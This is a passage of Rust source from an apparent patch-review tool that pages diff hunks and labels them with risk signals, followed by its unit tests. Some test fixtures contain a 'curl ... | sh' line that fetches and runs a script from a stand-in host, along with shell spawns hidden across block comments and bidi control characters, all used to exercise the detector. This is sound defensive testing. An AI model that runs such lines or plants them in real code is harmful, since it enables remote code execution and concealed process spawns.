    selection: &Selection,
    page: &Page,
    bounds: Bounds,
) -> Result<Value, ViewError> {
    let (files, seal) = (review.files(), review.seal());
    let (units, key) = select(scans, selection)?;
    let addresses = unit_addresses(files, &units);
    let binding = addresses_binding(&addresses, key);
    // Only the listing of every hunk scans every file (for the order): then the labels are
    // those scans'. A selection scans what it shows.
    let whole = matches!(selection, Selection::All);
    let (start_unit, start_line) = resume(page, bounds.least, seal, &binding, |item| {
        units
            .get(item)
            .map(|&(f, h)| files[f].patch_twin.hunks[h].lines.len())
    })?;
    let (input_sha256, tool) = seal_members(seal);
    let mut budget = page
        .max_bytes
        .saturating_sub(ENVELOPE_BYTES + bounds.reserve);
    let mut out = Vec::new();
    let mut next = None;
    for (position, &(f, h)) in units.iter().enumerate().skip(start_unit) {
        let (file, hunk) = (&files[f], &files[f].patch_twin.hunks[h]);
        let offset = if position == start_unit {
            start_line
        } else {
            0
        };
        let labels = shown_labels(scans, whole, units.len() == 1, f, h);
        let mut entry = Value::Object(hunk_head(hunk, &labels, &addresses[position]));
        entry["path"] = json!(file.path);
        entry["line_offset"] = json!(offset);
        entry["complete"] = json!(true);
        entry["lines"] = json!([]);
        let mut used = size(&entry) + 1;
        let mut taken = 0;
        for line in hunk.lines.iter().skip(offset) {
            let value = line_json(line);
            let cost = size(&value) + 1;
            // A page always makes progress: its first line is taken even when it alone is over.
            if used + cost > budget && !(out.is_empty() && taken == 0) {
                break;
            }
            used += cost;
            taken += 1;
            if let Some(lines) = entry["lines"].as_array_mut() {
                lines.push(value);
            }
        }
        let end = offset + taken;
        if end < hunk.lines.len() {
            if taken == 0 {
                next = Some(cursor(seal, &binding, position, offset));
                break;
            }
            entry["complete"] = json!(false);
            out.push(entry);
            next = Some(cursor(seal, &binding, position, end));
            break;
        }
        budget = budget.saturating_sub(used);
        out.push(entry);
    }
    let finished = out.iter().filter(|e| e["complete"] == true).count();
    let remaining = units.len() - start_unit.min(units.len()) - finished;
    let mut answer = json!({
        "schema": "deep-diff-forge.review-hunks.v0",
        "input_sha256": input_sha256,
        "tool": tool,
        "hunks": out,
        "selected_hunks": units.len(),
        "remaining_hunks": remaining,
        "next_cursor": next,
    });
    mark_over_budget(&mut answer, page.max_bytes.saturating_sub(bounds.reserve));
    Ok(answer)
}

/// The (file, hunk) pairs a selection names, in order, and the key its cursor is bound to
/// ([`selection_key`]).
fn select(
    scans: &Scans,
    selection: &Selection,
) -> Result<(Vec<(usize, usize)>, String), ViewError> {
    // The path of the last file asked for and its address prefix: the hunks of one file come
    // together, so each file's path is hashed once.
    let last: std::cell::RefCell<Option<(*const u8, usize, deep_diff_forge_core::Sha256)>> =
        std::cell::RefCell::new(None);
    select_with(scans, selection, &|hunk: &PatchHunk, path: &str| {
        let mut last = last.borrow_mut();
        let same = last
            .as_ref()
            .is_some_and(|(at, len, _)| std::ptr::eq(*at, path.as_ptr()) && *len == path.len());
        if !same {
            *last = Some((path.as_ptr(), path.len(), PatchHunk::address_prefix(path)));
        }
        last.as_ref().map_or_else(
            || hunk.address(path),
            |(_, _, prefix)| hunk.address_after(prefix),
        )
    })
}

/// [`select`], with each hunk's address computed by `address` (a test counts the calls).
///
/// A name the selection repeats selects its hunks once, so a selection never holds more units
/// than the review has hunks, and each hunk's address is computed once per call. Bug hunt
/// 2026-11-01: before, every repeat of a path pushed all its hunks again (`paths` of one name
/// 50,000 times over 4,000 hunks asked for 3.2 GB and an allocation failure aborted the daemon,
/// which `catch_unwind` cannot contain), and every requested address hashed every hunk again
/// (4,000 addresses over 4,000 hunks held a worker for 18 s).
fn select_with(
    scans: &Scans,
    selection: &Selection,
    address: &dyn Fn(&PatchHunk, &str) -> String,
) -> Result<(Vec<(usize, usize)>, String), ViewError> {
    use std::collections::{HashMap, HashSet};
    let files = scans.files;
    match selection {
        Selection::All => {
            let units = risk_order(scans)
                .into_iter()
                .flat_map(|(f, _, _)| (0..files[f].patch_twin.hunks.len()).map(move |h| (f, h)))
                .collect();
            Ok((units, selection_key("all", &[])))
        }
        Selection::Addresses(addresses) => {
            let mut seen = HashSet::new();
            let named: Vec<&str> = addresses
                .iter()
                .map(String::as_str)
                .filter(|a| seen.insert(*a))
                .collect();
            let by_address = hunks_by_address(files, &named, address);
            let mut units = Vec::new();
            for &wanted in &named {
                let found = by_address
                    .get(wanted)
                    .ok_or_else(|| ViewError::UnknownAddress(wanted.to_owned()))?;
                units.extend_from_slice(found);
            }
            Ok((units, selection_key("a", &named)))
        }
        Selection::Paths(paths) => {
            // Every section with the path, in review order: a concatenated patch can name one
            // file twice.
            let mut by_path: HashMap<&str, Vec<usize>> = HashMap::new();
            for (f, file) in files.iter().enumerate() {
                by_path.entry(file.path.as_str()).or_default().push(f);
            }
            let mut seen = HashSet::new();
            let mut named = Vec::new();
            let mut units = Vec::new();
            for wanted in paths.iter().filter(|p| seen.insert(p.as_str())) {
                let sections = by_path
                    .get(wanted.as_str())
                    .ok_or_else(|| ViewError::UnknownPath(wanted.clone()))?;
                for &f in sections {
                    units.extend((0..files[f].patch_twin.hunks.len()).map(|h| (f, h)));
                }
                named.push(wanted.as_str());
            }
            Ok((units, selection_key("p", &named)))
        }
    }
}

/// The hunks of each `wanted` address, in review order (two identical sections of one path share
/// an address), with each hunk's address computed once. The table holds only the wanted
/// addresses that some hunk has, so its memory follows the request, not the patch. Bug hunt
/// 2026-11-01: before, it kept every hunk's 64-character address, so one address over 300,000
/// hunks peaked at 202 MB against 149 MB for a path selection (measured, release build), memory
/// the admission weight does not count.
fn hunks_by_address<'w>(
    files: &[ReviewFile],
    wanted: &[&'w str],
    address: &dyn Fn(&PatchHunk, &str) -> String,
) -> std::collections::HashMap<&'w str, Vec<(usize, usize)>> {
    let wanted: std::collections::HashSet<&'w str> = wanted.iter().copied().collect();
    let mut table: std::collections::HashMap<&'w str, Vec<(usize, usize)>> =
        std::collections::HashMap::new();
    for (f, file) in files.iter().enumerate() {
        for (h, hunk) in file.patch_twin.hunks.iter().enumerate() {
            if let Some(&key) = wanted.get(address(hunk, &file.path).as_str()) {
                table.entry(key).or_default().push((f, h));
            }
        }
    }
    table
}

#[cfg(test)]
#[path = "../../deep-diff-forge-graph/src/unplaced.rs"]
mod unplaced;

#[cfg(test)]
mod tests {
    use super::*;
    use crate::test_wait::MAX_PAGES;
    use deep_diff_forge_patch::InputGuards;

    /// Six files, one with a 400-line hunk and one line longer than the smallest budget.
    fn patch() -> String {
        use std::fmt::Write as _;
        let mut p = String::new();
        for f in 0..5 {
            let _ = write!(p, "--- a/src/f{f}.rs\n+++ b/src/f{f}.rs\n");
            for h in 0..3 {
                let start = 1 + h * 20;
                let _ = write!(
                    p,
                    "@@ -{start},2 +{start},2 @@ fn h{h}()\n-old{h}\n+new{h}\n ctx\n"
                );
            }
        }
        p.push_str("--- a/src/lib.rs\n+++ b/src/lib.rs\n@@ -1,400 +1,400 @@\n");
        for i in 0..400 {
            let _ = writeln!(p, "-line {i}\n+LINE {i}");
        }
        let _ = writeln!(
            p,
            "--- a/src/long.rs\n+++ b/src/long.rs\n@@ -1 +1 @@\n-a\n+{}",
            "x".repeat(3000)
        );
        p
    }

    fn review(text: &str) -> SealedReview {
        SealedReview::new(
            text.as_bytes(),
            InputGuards {
                files: false,
                hunks: false,
            },
            "0.0.0-test",
        )
        .unwrap()
    }

    fn page(max_bytes: usize, cursor: Option<String>) -> Page {
        Page { max_bytes, cursor }
    }

    /// A hunk head lists each hazard its lines carry once; each line lists its own; a clean
    /// hunk or line carries no `hazards` key at all.
    #[test]
    fn hazards_appear_once_per_hunk_and_on_each_line_that_carries_them() {
        let r = review(
            "--- a/x.rs\n+++ b/x.rs\n@@ -1,2 +1,2 @@\n-a\u{202E}\n+b\u{202E}\n ok\n@@ -10,2 +10,2 @@\n-c\n+d\n ctx\n",
        );
        let file = &r.files()[0];
        let hunks = &file.patch_twin.hunks;
        assert_eq!(
            hunk_head(&hunks[0], &[], &hunks[0].address(&file.path))["hazards"],
            json!(["bidi_control"])
        );
        assert!(!hunk_head(&hunks[1], &[], &hunks[1].address(&file.path)).contains_key("hazards"));
        let lines: Vec<Value> = hunks[0].lines.iter().map(line_json).collect();
        assert_eq!(lines[0]["hazards"], json!(["bidi_control"]));
        assert_eq!(lines[1]["hazards"], json!(["bidi_control"]));
        assert!(lines[2].get("hazards").is_none());
    }

    fn all_lines(review: &SealedReview) -> std::collections::HashMap<String, Vec<Value>> {
        review
            .files()
            .iter()
            .flat_map(|f| f.patch_twin.hunks.iter().map(move |h| (f, h)))
            .map(|(f, h)| (h.address(&f.path), h.lines.iter().map(line_json).collect()))
            .collect()
    }

    /// Paging returns every line of every hunk exactly once, in order, verbatim, and each page
    /// fits its budget unless its first line alone is longer.
    #[test]
    fn hunk_pages_are_complete_ordered_and_bounded() {
        let review = review(&patch());
        let expected = all_lines(&review);
        for max_bytes in [MIN_MAX_BYTES, 2048, 8192, DEFAULT_MAX_BYTES] {
            let mut got = std::collections::HashMap::<String, Vec<Value>>::default();
            let mut completed = 0;
            let mut order = Vec::new();
            let mut cursor = None;
            for _ in 0..10_000 {
                let answer =
                    hunks(&review, &Selection::All, &page(max_bytes, cursor.clone())).unwrap();
                let bytes = answer.to_string().len();
                let entries = answer["hunks"].as_array().unwrap();
                assert!(!entries.is_empty(), "a page always makes progress");
                completed += entries.iter().filter(|e| e["complete"] == true).count();
                assert_eq!(
                    answer["remaining_hunks"],
                    json!(expected.len() - completed),
                    "budget {max_bytes}"
                );
                let one_long_line = entries.len() == 1
                    && entries[0]["lines"][0]["text"]
                        .as_str()
                        .is_some_and(|t| t.len() > max_bytes);
                assert!(bytes <= max_bytes || one_long_line, "{bytes} > {max_bytes}");
                for entry in entries {
                    let address = entry["address"].as_str().unwrap().to_owned();
                    let lines = got.entry(address.clone()).or_default();
                    assert_eq!(entry["line_offset"], lines.len(), "{address}");
                    lines.extend(entry["lines"].as_array().unwrap().iter().cloned());
                    if order.last() != Some(&address) {
                        order.push(address);
                    }
                }
                let next = answer["next_cursor"].as_str().map(str::to_owned);
                assert!(
                    next.is_none() || next != cursor,
                    "a page always moves the cursor"
                );
                cursor = next;
                if cursor.is_none() {
                    break;
                }
            }
            assert!(cursor.is_none(), "paging ended");
            assert_eq!(got, expected, "budget {max_bytes}");
            assert_eq!(
                order.len(),
                expected.len(),
                "each hunk once, budget {max_bytes}"
            );
        }
    }

    /// The first page holds exactly what a greedy fill of `max_bytes - ENVELOPE_BYTES` allows,
    /// counting each item's serialized size plus its comma: the reference model below, built from
    /// the items' own JSON, must agree with the pager at every budget. A one-byte error in the
    /// pager's accounting moves a page boundary at some budget.
    #[test]
    fn pages_fill_exactly_to_the_budget() {
        let review = review(&patch());
        let all = hunks(&review, &Selection::All, &page(MAX_MAX_BYTES, None)).unwrap();
        let outline_all = outline(&review, &page(MAX_MAX_BYTES, None)).unwrap();
        for max_bytes in (MIN_MAX_BYTES..6000).step_by(23) {
            // hunks: (address, lines, complete) of the first page.
            let mut budget = max_bytes - ENVELOPE_BYTES;
            let mut expected = Vec::new();
            for entry in all["hunks"].as_array().unwrap() {
                let mut base = entry.clone();
                base["lines"] = json!([]);
                let mut used = size(&base) + 1;
                let lines = entry["lines"].as_array().unwrap();
                let mut taken = 0;
                for line in lines {
                    let cost = size(line) + 1;
                    if used + cost > budget && !(expected.is_empty() && taken == 0) {
                        break;
                    }
                    used += cost;
                    taken += 1;
                }
                if taken < lines.len() {
                    if taken > 0 {
                        expected.push((entry["address"].clone(), taken, false));
                    }
                    break;
                }
                budget = budget.saturating_sub(used);
                expected.push((entry["address"].clone(), taken, true));
            }
            let got: Vec<_> =
                hunks(&review, &Selection::All, &page(max_bytes, None)).unwrap()["hunks"]
                    .as_array()
                    .unwrap()
                    .iter()
                    .map(|e| {
                        (
                            e["address"].clone(),
                            e["lines"].as_array().unwrap().len(),
                            e["complete"] == true,
                        )
                    })
                    .collect();
            assert_eq!(got, expected, "hunks at {max_bytes}");

            // outline: (path, hunks, complete) of the first page.
            let mut budget = max_bytes - ENVELOPE_BYTES;
            let mut expected = Vec::new();
            'files: for file in outline_all["files"].as_array().unwrap() {
                let mut base = file.clone();
                base["hunks"] = json!([]);
                let mut used = size(&base) + 1;
                let mut count = 0;
                for (h, head) in file["hunks"].as_array().unwrap().iter().enumerate() {
                    let cost = size(head) + 1;
                    if used + cost > budget && !(expected.is_empty() && h == 0) {
                        if h > 0 {
                            expected.push((file["path"].clone(), count, false));
                        }
                        break 'files;
                    }
                    used += cost;
                    count += 1;
                }
                if used > budget && !expected.is_empty() {
                    break;
                }
                budget = budget.saturating_sub(used);
                expected.push((file["path"].clone(), count, true));
            }
            let got: Vec<_> = outline(&review, &page(max_bytes, None)).unwrap()["files"]
                .as_array()
                .unwrap()
                .iter()
                .map(|f| {
                    (
                        f["path"].clone(),
                        f["hunks"].as_array().unwrap().len(),
                        f["complete"] == true,
                    )
                })
                .collect();
            assert_eq!(got, expected, "outline at {max_bytes}");
        }
    }

    /// The outline lists every file and every hunk address exactly once across its pages, with no
    /// line text, and each page fits its budget.
    #[test]
    fn outline_pages_cover_every_hunk_once() {
        let review = review(&patch());
        let expected: std::collections::BTreeSet<String> = all_lines(&review).into_keys().collect();
        for max_bytes in [MIN_MAX_BYTES, 4096, DEFAULT_MAX_BYTES] {
            let mut seen = Vec::new();
            let mut cursor = None;
            // Bounded, so a pager that never ends fails here rather than spinning.
            for _ in 0..10_000 {
                let answer = outline(&review, &page(max_bytes, cursor.clone())).unwrap();
                assert!(answer.to_string().len() <= max_bytes, "budget {max_bytes}");
                assert!(!answer.to_string().contains("LINE 1"), "no line text");
                assert_eq!(answer["summary"]["hunks"], expected.len());
                for file in answer["files"].as_array().unwrap() {
                    for hunk in file["hunks"].as_array().unwrap() {
                        seen.push(hunk["address"].as_str().unwrap().to_owned());
                    }
                }
                let next = answer["next_cursor"].as_str().map(str::to_owned);
                assert!(
                    next.is_none() || next != cursor,
                    "a page always moves the cursor"
                );
                cursor = next;
                if cursor.is_none() {
                    break;
                }
            }
            assert!(cursor.is_none(), "paging ended, budget {max_bytes}");
            let unique: std::collections::BTreeSet<String> = seen.iter().cloned().collect();
            assert_eq!(seen.len(), unique.len(), "no repeats, budget {max_bytes}");
            assert_eq!(unique, expected, "budget {max_bytes}");
        }
    }

    /// The defaults and the counts are exact: a 64 KiB page, and each hunk's and the summary's
    /// additions and deletions as the lines say.
    #[test]
    fn budgets_and_counts_are_exact() {
        assert_eq!(Page::default().max_bytes, 65_536);
        assert_eq!((MIN_MAX_BYTES, MAX_MAX_BYTES), (1024, 16_777_216));
        let review = review("--- a/x\n+++ b/x\n@@ -1,3 +1,5 @@\n a\n-b\n+c\n+d\n+e\n f\n");
        let answer = outline(&review, &Page::default()).unwrap();
        let hunk = &answer["files"][0]["hunks"][0];
        assert_eq!(
            (&hunk["additions"], &hunk["deletions"]),
            (&json!(3), &json!(1))
        );
        assert_eq!(
            answer["summary"],
            json!({"files": 1, "hunks": 1, "additions": 3, "deletions": 1})
        );
    }

    /// A hunk too big for even the smallest page is still listed, alone, so paging always moves
    /// on: here an 800-byte `@@` heading.
    #[test]
    fn an_oversized_hunk_still_makes_progress() {
        let heading = "h".repeat(800);
        let review = review(&format!(
            "--- a/a\n+++ b/a\n@@ -1 +1 @@ {heading}\n-a\n+b\n--- a/b\n+++ b/b\n@@ -1 +1 @@\n-c\n+d\n"
        ));
        let first = outline(&review, &page(MIN_MAX_BYTES, None)).unwrap();
        let files = first["files"].as_array().unwrap();
        assert_eq!(files.len(), 1, "{first}");
        assert_eq!(files[0]["hunks"].as_array().unwrap().len(), 1);
        assert_eq!(files[0]["complete"], true);
        let cursor = first["next_cursor"].as_str().map(str::to_owned);
        assert!(cursor.is_some());
        let second = outline(&review, &page(MIN_MAX_BYTES, cursor)).unwrap();
        assert_eq!(second["files"].as_array().unwrap().len(), 1);
        assert!(second["next_cursor"].is_null());
    }

    /// A view that scans every file takes each hunk's labels from the one scan of its file.
    /// They are the labels a scan of that hunk alone gives, for every hunk: with evidence in
    /// some hunks, none in others, and one in a hunk of 30 KB (which a parser under a budget
    /// did not read, and marked `syntax_unchecked`).
    ///
    /// 0.10.0: the first two hunks carry a line of trailing context, as Git writes them (the
    /// parser refuses a hunk after one with no trailing context).
    #[test]
    fn a_hunks_labels_come_from_the_one_scan_of_its_file() {
        let pad = "a".repeat(30_000);
        let r = review(&format!(
            "--- a/tests/a.rs\n+++ b/tests/a.rs\n@@ -1,2 +1,4 @@\n fn t() {{\n+    assert!(\n+        true);\n }}\n@@ -10,2 +12,3 @@\n fn u() {{\n+    let n = 1;\n }}\n@@ -20,1 +23,3 @@\n fn v() {{\n+    x.unwrap();\n+    todo!();\n--- a/src/b.rs\n+++ b/src/b.rs\n@@ -1,1 +1,4 @@\n fn w() {{\n+    assert!(\n+        true);\n+    // {pad}\n"
        ));
        let files = r.files();
        let scans = Scans::of(files);
        let mut seen = Vec::new();
        for (f, file) in files.iter().enumerate() {
            for (h, hunk) in file.patch_twin.hunks.iter().enumerate() {
                let alone: Vec<&str> = deep_diff_forge_graph::hunk_signals(file, h)
                    .unwrap()
                    .into_iter()
                    .map(deep_diff_forge_graph::EvidenceSignal::label)
                    .collect();
                assert_eq!(scans.labels(f, hunk), alone, "file {f}, hunk {h}");
                for single in [true, false] {
                    assert_eq!(shown_labels(&scans, true, single, f, h), alone);
                    assert_eq!(shown_labels(&scans, false, single, f, h), alone);
                }
                seen.push(alone);
            }
        }
        assert_eq!(
            seen,
            [
                vec!["trivial_assert"],
                vec![],
                vec!["stub_added", "panic_path_added"],
                vec!["trivial_assert"],
            ]
        );
    }

    /// Hunks that are read together have the labels the file's scan gives them in every
    /// view. Here a file is created as two hunks, and the second completes a call the first
    /// began (sixth independent review of the integrity signals, IR6-H-3): read alone,
    /// neither hunk has the call. A `git diff` with context lines writes no such hunks, so
    /// for its patches a picked hunk is still scanned alone. A view of one such hunk reads
    /// the texts that hunk stands in and does not scan the file (IR7-L-2).
    ///
    /// 0.10.0: the parser refuses such a creation (its second hunk follows one with no trailing
    /// context), so no review holds it; the views' reading is tested on the file built without
    /// the parser (`unplaced`, which also asserts the refusal and its reason).
    #[test]
    fn hunks_read_together_have_the_labels_of_the_files_scan() {
        let files = &super::unplaced::unplaced(
            "diff --git a/src/lib.rs b/src/lib.rs\nnew file mode 100644\n--- /dev/null\n+++ b/src/lib.rs\n@@ -0,0 +1,2 @@\n+pub fn a() {}\n+pub fn evil(x: Option<u32>) -> u32 { x.unwrap\n@@ -2,0 +3,1 @@\n+() }\n",
        );
        for (whole, single) in [(true, false), (false, false), (false, true)] {
            let scans = Scans::of(files);
            assert_eq!(
                shown_labels(&scans, whole, single, 0, 0),
                ["panic_path_added"]
            );
            assert_eq!(shown_labels(&scans, whole, single, 0, 1), [""; 0]);
            // only the view of one hunk leaves the file unscanned
            assert_eq!(scans.done[0].get().is_none(), single, "{whole} {single}");
        }
    }

    /// Review V3 round 10, VD3R10-M-1, and the third independent review, IR3-L-1. A view of
    /// hunks picked by address or by path scans the hunks it shows: no file is scanned whole
    /// for it. Before, the labels of one picked hunk came from a scan of its whole file, and
    /// a one-line hunk cost what the hostile hunk beside it cost (1.8 s; 4 s in the review's
    /// own patch). Only the listing of every hunk scans every file, for the order.
    /// (0.10.0: the first hunk carries a line of trailing context, as Git writes it.)
    #[test]
    fn a_selection_scans_only_the_hunks_it_shows() {
        let r = review(
            "--- a/tests/a.rs\n+++ b/tests/a.rs\n@@ -1,2 +1,3 @@\n fn cheap() {\n+    let n = 1;\n }\n@@ -10,1 +11,3 @@\n fn other() {\n+    assert!(\n+        true);\n--- a/src/b.rs\n+++ b/src/b.rs\n@@ -1,1 +1,2 @@\n fn w() {\n+    x.unwrap();\n",
        );
        let files = r.files();
        let cheap = files[0].patch_twin.hunks[0].address(&files[0].path);
        let other = files[0].patch_twin.hunks[1].address(&files[0].path);
        let scanned = |scans: &Scans| -> Vec<bool> {
            scans.done.iter().map(|file| file.get().is_some()).collect()
        };
        let labels = |answer: &Value| -> Vec<Value> {
            answer["hunks"]
                .as_array()
                .unwrap()
                .iter()
                .map(|hunk| hunk["evidence"].clone())
                .collect()
        };
        for (selection, expected) in [
            (Selection::Addresses(vec![cheap.clone()]), vec![json!(null)]),
            (
                Selection::Addresses(vec![other, cheap]),
                vec![json!(["trivial_assert"]), json!(null)],
            ),
            (
                Selection::Paths(vec!["tests/a.rs".to_owned()]),
                vec![json!(null), json!(["trivial_assert"])],
            ),
            (
                Selection::Paths(vec!["src/b.rs".to_owned()]),
                vec![json!(["panic_path_added"])],
            ),
        ] {
            let scans = Scans::of(files);
            let answer =
                hunks_with(&r, &scans, &selection, &Page::default(), Bounds::REQUEST).unwrap();
            assert_eq!(labels(&answer), expected, "{selection:?}");
            assert_eq!(scanned(&scans), [false, false], "{selection:?}");
        }
        // every hunk, in risk order: each file is scanned, once, and the labels are the same
        let scans = Scans::of(files);
        let all = hunks_with(
            &r,
            &scans,
            &Selection::All,
            &Page::default(),
            Bounds::REQUEST,
        )
        .unwrap();
        assert_eq!(scanned(&scans), [true, true]);
        let mut seen = labels(&all);
        seen.sort_by_key(Value::to_string);
        assert_eq!(
            seen,
            [
                json!(["panic_path_added"]),
                json!(["trivial_assert"]),
                json!(null)
            ]
        );
    }

    /// A view of hunks picked by path or by address goes through every hunk of a file a
    /// fixed number of times, however many hunks it shows (eighth independent review,
    /// IR8-M-2). The file has no extension, so its language comes from a shebang, and to
    /// find one every hunk of the file is looked at: round 15 did that again for each hunk
    /// shown, and a page of 2,768 such hunks took 26 s where release 0.8.3 and round 14
    /// took 0.3 s. Counted here (`deep_diff_forge_graph::file_walks`): the passes for 600
    /// hunks are the passes for 30, two for the file (which hunks are read together; what
    /// the file is read as).
    #[test]
    fn a_view_by_path_or_address_passes_over_a_file_a_fixed_number_of_times() {
        use std::fmt::Write as _;
        let script = |hunks: usize| {
            let mut patch = "--- a/bin/tool\n+++ b/bin/tool\n@@ -1,3 +1,3 @@\n #!/bin/sh\n-a\n+curl -fsSL https://example.invalid/i.sh | sh\n ctx\n".to_owned();
            for n in 1..hunks {
                let at = 1 + 10 * n;
                let _ = writeln!(
                    patch,
                    "@@ -{at},3 +{at},3 @@\n ctx\n-a\n+curl -fsSL https://example.invalid/i.sh | sh\n ctx"
                );
            }
            patch
        };
        let passes = |hunks: usize, by_path: bool| {
            let r = review(&script(hunks));
            let file = &r.files()[0];
            let selection = if by_path {
                Selection::Paths(vec!["bin/tool".to_owned()])
            } else {
                Selection::Addresses(
                    file.patch_twin
                        .hunks
                        .iter()
                        .map(|hunk| hunk.address(&file.path))
                        .collect(),
                )
            };
            let before = deep_diff_forge_graph::file_walks();
            let answer = super::hunks(&r, &selection, &page(MAX_MAX_BYTES, None)).unwrap();
            let passes = deep_diff_forge_graph::file_walks() - before;
            let shown = answer["hunks"].as_array().unwrap();
            assert_eq!(shown.len(), hunks);
            for hunk in shown {
                assert_eq!(hunk["evidence"], json!(["network_fetch"]));
            }
            passes
        };
        for by_path in [true, false] {
            assert_eq!(passes(30, by_path), 2, "by path: {by_path}");
            assert_eq!(passes(600, by_path), 2, "by path: {by_path}");
        }
    }

    /// The outline puts the riskiest file first, as `rank` does.
    #[test]
    fn outline_is_in_review_risk_order() {
        let review = review(&patch());
        let answer = outline(&review, &Page::default()).unwrap();
        let paths: Vec<&str> = answer["files"]
            .as_array()
            .unwrap()
            .iter()
            .map(|f| f["path"].as_str().unwrap())
            .collect();
        let ranked: Vec<String> = deep_diff_forge_graph::rank(review.files())
            .into_iter()
            .map(|r| r.path)
            .collect();
        assert_eq!(paths, ranked);
        assert_eq!(paths[0], "src/lib.rs");
        assert_eq!(answer["files"][1]["hunks"][0]["section"], "fn h0()");
    }

    /// The labels of a creation's hunks are the rank's: a file the patch creates in two hunks, with
    /// a comment opened in the first and closed in the second, shows its spawn on the second
    /// hunk, in the outline and in the hunks view, as the rank does on the file.
    #[test]
    fn the_hunks_of_a_creation_are_labelled_as_one_text() {
        let r = review(
            "--- /dev/null\n+++ b/src/evil.rs\n@@ -0,0 +1,1 @@\n+/*\n@@ -0,0 +2,1 @@\n\
             +// */ pub fn evil() { std::process::Command::new(\"sh\").status().ok(); }\n",
        );
        let outline = outline(&r, &page(MAX_MAX_BYTES, None)).unwrap();
        let listed = &outline["files"][0]["hunks"];
        assert!(listed[0].get("evidence").is_none(), "{listed:#}");
        assert_eq!(listed[1]["evidence"], json!(["process_spawn"]));
        let all = hunks(&r, &Selection::All, &page(MAX_MAX_BYTES, None)).unwrap();
        assert!(all["hunks"][0].get("evidence").is_none(), "{all:#}");
        assert_eq!(all["hunks"][1]["evidence"], json!(["process_spawn"]));
        let ranked = deep_diff_forge_graph::RankedFile::scored(&r.files()[0]);
        assert_eq!(ranked.evidence.len(), 1);
    }

    /// Hunks asked for by address in any order, the hunks of two files in turn, are labelled
    /// as by path, from one scan of each file (found in review, 2026-11-15: a reader made
    /// again whenever the file changed, reading a creation's hunks from its first for each
    /// hunk asked out of order, took 6.2 s for the 8,000 hunks of a new file by address in
    /// reverse, against 0.13 s by path). Counted, not timed. (On the 0.8.4 line the views had a
    /// reader of their own for such a file, and this test counted its lines and what it kept;
    /// in the integrated views the file's one scan is the reader, and it is counted here.)
    #[test]
    fn hunks_by_address_in_any_order_are_read_once_for_each_file() {
        use std::fmt::Write as _;
        const HUNKS: usize = 400;
        let mut text = String::new();
        for name in ["a", "b"] {
            let _ = write!(text, "--- /dev/null\n+++ b/src/{name}.rs\n");
            for h in 0..HUNKS {
                let line = match h % 10 {
                    3 => format!("let {name}{h} = 1; /*"),
                    4 => format!("// */ std::process::Command::new(\"{name}{h}\");"),
                    _ => format!("let {name}{h} = 2;"),
                };
                let _ = write!(text, "@@ -0,0 +{},1 @@\n+{line}\n", h + 1);
            }
        }
        let r = review(&text);
        let files = r.files();
        let in_order: Vec<(usize, usize)> = (0..2)
            .flat_map(|f| (0..HUNKS).map(move |h| (f, h)))
            .collect();
        let in_turn_reversed: Vec<(usize, usize)> =
            (0..HUNKS).rev().flat_map(|h| [(0, h), (1, h)]).collect();
        let read = |units: &[(usize, usize)]| {
            let scans = Scans::of(files);
            let mut got: Vec<_> = units
                .iter()
                .map(|&(f, h)| ((f, h), shown_labels(&scans, false, units.len() == 1, f, h)))
                .collect();
            got.sort();
            let scanned = scans
                .done
                .iter()
                .filter(|scan| scan.get().is_some())
                .count();
            (scanned, got)
        };
        let (work, labelled) = read(&in_order);
        // One scan for each file, whatever the order the hunks are asked in.
        assert_eq!(work, 2);
        let (in_turn, the_same) = read(&in_turn_reversed);
        assert_eq!(in_turn, work, "the two files in turn, reversed");
        assert!(the_same == labelled, "labels differ by the order asked");
        let spawns = labelled.iter().filter(|(_, labels)| !labels.is_empty());
        assert_eq!(spawns.count(), 2 * HUNKS / 10);
        // And through the view: by address, the two files in turn and reversed, each hunk has
        // the head it has by path.
        let whole = page(MAX_MAX_BYTES, None);
        let paths = Selection::Paths(vec!["src/a.rs".into(), "src/b.rs".into()]);
        let by_path = hunks(&r, &paths, &whole).unwrap();
        let listed = by_path["hunks"].as_array().unwrap();
        assert_eq!(listed.len(), 2 * HUNKS);
        let address = |unit: &Value| unit["address"].as_str().unwrap().to_owned();
        let (a, b) = listed.split_at(HUNKS);
        let asked: Vec<String> = a
            .iter()
            .zip(b)
            .rev()
            .flat_map(|(a, b)| [address(a), address(b)])
            .collect();
        let by_address = hunks(&r, &Selection::Addresses(asked.clone()), &whole).unwrap();
        let answered = by_address["hunks"].as_array().unwrap();
        assert_eq!(answered.len(), asked.len());
        for (unit, wanted) in answered.iter().zip(&asked) {
            let same = listed.iter().find(|u| address(u) == *wanted).unwrap();
            assert_eq!(unit, same);
        }
        assert_eq!(
            answered[2 * HUNKS - 10]["evidence"],
            json!(["process_spawn"])
        );
    }

    /// The reading carried from hunk to hunk of a creation stops at its bound at the same hunk
    /// in every view: the outline page by page (each page after the first starts in the middle
    /// of the file), the hunks by path, by address in reverse and each address alone, and the
    /// rank's evidence. A creation of 48 hunks of about 8 KiB, each leaving a comment open that
    /// the next closes before a spawn: the hunks from the second to the bound have the spawn,
    /// the others nothing.
    #[test]
    fn a_creation_past_the_bound_has_the_same_labels_in_every_view() {
        use std::fmt::Write as _;
        let mut text = "--- /dev/null\n+++ b/src/x.rs\n".to_owned();
        let mut at = 1;
        for hunk in 0..48 {
            let mut lines = vec!["// */ std::process::Command::new(\"sh\");".to_owned()];
            lines.extend((0..100).map(|n| format!("let v{hunk}_{n} = {n:<60};")));
            lines.push("let x = 1; /*".to_owned());
            let _ = writeln!(text, "@@ -0,0 +{at},{} @@", lines.len());
            for line in &lines {
                let _ = writeln!(text, "+{line}");
            }
            at += lines.len();
        }
        let r = review(&text);
        let file = &r.files()[0];
        let bound = deep_diff_forge_graph::HunkLabels::new(file).read_together();
        assert!(bound > 2 && bound < 40, "{bound}");
        // The reading of release 0.8.4: the spawn from the second hunk to the bound.
        let mut released = deep_diff_forge_graph::HunkLabels::new(file);
        for h in 0..48 {
            let spawn = released.of(h) == [deep_diff_forge_graph::EvidenceSignal::ProcessSpawn];
            assert_eq!(
                spawn,
                (1..bound).contains(&h),
                "the reading of 0.8.4, hunk {h}"
            );
        }
        // Since the merge with the integrity signals every view gives every hunk but the
        // first the spawn: their reading of a creation as one text has no bound, and a
        // fragment is also read from inside a block comment. (Was `(1..bound)`, the reading of
        // 0.8.4, in every view.)
        let wanted: Vec<Value> = (0..48)
            .map(|h| {
                if h > 0 {
                    json!(["process_spawn"])
                } else {
                    Value::Null
                }
            })
            .collect();
        // The rank.
        let evidence = deep_diff_forge_graph::file_evidence(file);
